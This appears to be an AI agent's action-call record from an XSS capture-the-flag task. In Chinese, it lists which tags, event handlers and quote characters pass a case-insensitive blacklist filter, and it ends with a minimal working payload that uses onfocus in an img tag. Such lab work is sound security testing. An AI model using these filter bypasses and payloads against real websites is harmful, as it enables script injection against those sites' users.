# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 绕过约束清单确认 (1-3-2)\n\n### 大小写敏感性\n- **过滤为case-insensitive**：`\u003cScRiPt\u003e` 仍被 'script' 拦截，`OnErRoR` 仍被 'onerror' 拦截。服务端在匹配前对小写化。\n\n### 黑名单完整列表（含1-3-3新发现）\n- `script`、`onerror`、`onload`、`svg`、`'`（单引号字符）\n\n### 通过过滤的事件处理器\n- `onfocus` + 双引号 `\"XSS\"` → **成功返回flag**\n- `onfocus` + 反引号 `` `XSS` `` → **成功返回flag**\n- `onfocus` + 正则 `/XSS/` → 通过过滤但alert显示 /XSS/（非字符串）\n- `ontoggle`（含换行分割）→ 通过过滤但触发服务端JS求值命中 unconfigurable property\n- `onafterprint` → 同上\n\n### 引号替代方案判定\n| 引号类型 | 是否通过过滤 | 是否有效 |\n|---------|------------|----------|\n| 单引号 `'` | ✗ 被拦截 | N/A |\n| 双引号 `\"` | ✓ | ✓ alert显示XSS |\n| 反引号 `` ` `` | ✓ | ✓ alert显示XSS |\n| 无引号/正则 | ✓ | ✗ 非字符串值 |\n\n### 最终可用绕过约束\n- 事件处理器：`onfocus`（已验证可用）\n- 引号：双引号 `\"` 或反引号 `` ` ``\n- 标签：`\u003cimg\u003e` `\u003cinput\u003e` 可用（`\u003csvg\u003e` 被禁）\n- 最简有效payload：`\u003cimg src=x onfocus=alert(\"XSS\")\u003e`","identifier":"bypass_constraint_profile","next_movements":[{"id":"encoding_bypass_test","op":"done"}]}
```

